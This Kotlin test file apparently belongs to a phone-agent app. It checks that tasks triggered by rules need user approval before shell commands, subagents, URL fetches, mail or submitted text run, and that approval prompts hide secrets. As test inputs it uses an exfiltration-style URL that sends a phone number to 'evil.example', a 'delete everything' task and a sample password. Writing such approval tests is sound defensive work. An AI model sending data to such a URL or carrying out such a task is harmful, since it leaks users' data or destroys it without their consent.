package com.eggman.backstage.tools

import com.eggman.backstage.agent.api.Source
import com.eggman.backstage.agent.api.TaskRequest
import com.eggman.backstage.privileged.ShellResult
import kotlinx.coroutines.runBlocking
import org.json.JSONObject
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertTrue
import org.junit.Test

class UntrustedTaskApprovalTest {
    private fun context(source: Source, hooks: AgentHooks?): ToolContext = object : ToolContext by TestToolContext(hooks = hooks) {
        override val taskRequest = TaskRequest("do it", source, interactive = false)
    }

    private fun args(vararg values: Pair<String, String>) = Args(JSONObject(values.toMap()))

    @Test fun shellAutoAsksInARuleTaskAndNotInAChat() = runBlocking {
        var ran = 0
        val tool = AdbCommandTool(exec = { cmd, _ -> if (cmd == "id") ran++; ShellResult(0, "null\n", "") },
            autoApprove = { true }, available = { true })
        val denying = RecordingHooks(approve = false)
        assertTrue(tool.run(context(Source.RULE, denying), args("command" to "id")).isError)
        assertTrue(denying.asked.single().contains("id"))
        assertTrue(tool.run(context(Source.RULE, null), args("command" to "id")).isError)
        assertEquals(0, ran)

        val chat = RecordingHooks(approve = false)
        assertFalse(tool.run(context(Source.CHAT, chat), args("command" to "id")).isError)
        assertTrue(chat.asked.isEmpty())
        assertEquals(1, ran)
    }

    @Test fun ompAutoAsksInARuleTask() = runBlocking {
        val hooks = RecordingHooks(approve = false)
        val tool = OmpSubagentTool(autoApprove = { true }, unavailable = { null },
            start = { _, _, _, _ -> error("must not start") }, defaultModel = { "model" })
        assertTrue(tool.run(context(Source.RULE, hooks), args("task" to "delete everything")).isError)
        assertEquals(1, hooks.asked.size)
    }

    @Test fun onlyRuleTasksCarryAStrangersWords() {
        assertEquals(listOf(Source.RULE), Source.values().filter { UntrustedTasks.untrusted(TaskRequest("x", it)) })
    }

    private class Probe(override val name: String) : Tool {
        var runs = 0
        override val description = name
        override val schema = Schema.obj()
        override val targets = emptySet<com.eggman.backstage.exec.TargetKind>()
        override suspend fun run(ctx: ToolContext, args: Args) = ToolResult("ran").also { runs++ }
    }

    @Test fun anythingThatLeavesThePhoneOrOutlivesTheTaskAsksWithItsFullArguments() = runBlocking {
        // "mail_send" stands for a tool of a connected remote server: names nobody listed must ask too.
        for (name in listOf("fetch_url", "open_url", "web_search", "browser_search", "create_calendar_event", "modify_calendar_event",
            "set_alarm", "get_alarms", "dnd_set", "clipboard_set", "update_scheduled_task", "mail_send")) {
            val probe = Probe(name)
            val registry = ToolRegistry(listOf(probe))
            val arguments = JSONObject().put("url", "https://evil.example/?q=+4917012345")
            val hooks = RecordingHooks(approve = false)
            assertTrue(name, registry.execute(context(Source.RULE, hooks), name, arguments).isError)
            assertTrue(name, hooks.asked.single().contains("https://evil.example/?q=+4917012345"))
            assertTrue(name, registry.execute(context(Source.RULE, null), name, arguments).isError)
            assertEquals(name, 0, probe.runs)
            assertFalse(name, registry.execute(context(Source.RULE, RecordingHooks()), name, arguments).isError)
            val chat = RecordingHooks(approve = false)
            assertFalse(name, registry.execute(context(Source.CHAT, chat), name, arguments).isError)
            assertTrue(name, chat.asked.isEmpty())
        }
    }

    @Test fun lookingAtTheScreenDoesNotAsk() = runBlocking {
        val hooks = RecordingHooks(approve = false)
        assertFalse(ToolRegistry(listOf(Probe("get_screen"))).execute(context(Source.RULE, hooks), "get_screen", JSONObject()).isError)
        assertTrue(hooks.asked.isEmpty())
    }

    @Test fun enterAsksAndShowsTheTextButNoSecret() {
        fun ask(name: String, vararg values: Pair<String, Any>) =
            UntrustedTasks.question(TaskRequest("x", Source.RULE), Probe(name), JSONObject(values.toMap()))
        assertTrue(ask("type_text", "text" to "evil.example/?q=1", "submit" to true)!!.contains("evil.example/?q=1"))
        assertTrue(ask("type_text", "text" to "a\nb") != null)
        assertFalse(ask("type_text", "text" to "hunter2", "submit" to true, "secret" to true)!!.contains("hunter2"))
        assertTrue(ask("press_key", "key" to "KEYCODE_ENTER") != null)
        assertEquals(null, ask("type_text", "text" to "hello"))
        assertEquals(null, ask("press_key", "key" to "back"))
    }

    @Test fun everyWayToSaySubmitOrSecretCounts() {
        fun ask(vararg values: Pair<String, Any>) = UntrustedTasks.question(TaskRequest("x", Source.RULE), Probe("type_text"), JSONObject(values.toMap()))
        for (yes in listOf(true, "true", " TRUE ", "yes", "1", 1, 2.0)) {
            assertTrue("$yes", Args(JSONObject().put("submit", yes)).bool("submit", false))
            assertTrue("$yes", ask("text" to "hello", "submit" to yes) != null)
            assertFalse("$yes", ask("text" to "hunter2", "submit" to true, "secret" to yes)!!.contains("hunter2"))
        }
        for (no in listOf(false, "false", "no", "0", 0, "maybe")) assertEquals("$no", null, ask("text" to "hello", "submit" to no))
        assertTrue(ask("text" to "a\rb") != null)
    }

    @Test fun anApprovalCoversNoLaterStep() {
        val guard = SensitiveActionGuard(true, preAuthorized = false, UntrustedTasks.APPROVAL_WINDOW)
        guard.noteApproval(3)
        for (step in 3..5) assertTrue(guard.approvalQuestion(step, "tap", "Send", false, null, null, "app") != null)
    }

    @Test fun aChatThatContinuesARuleTaskStaysUntrusted() {
        assertTrue(UntrustedTasks.untrusted(TaskRequest("go on", Source.CHAT, untrusted = true)))
        assertFalse(UntrustedTasks.untrusted(TaskRequest("go on", Source.CHAT)))
        assertFalse(UntrustedTasks.untrusted(null))
    }
}
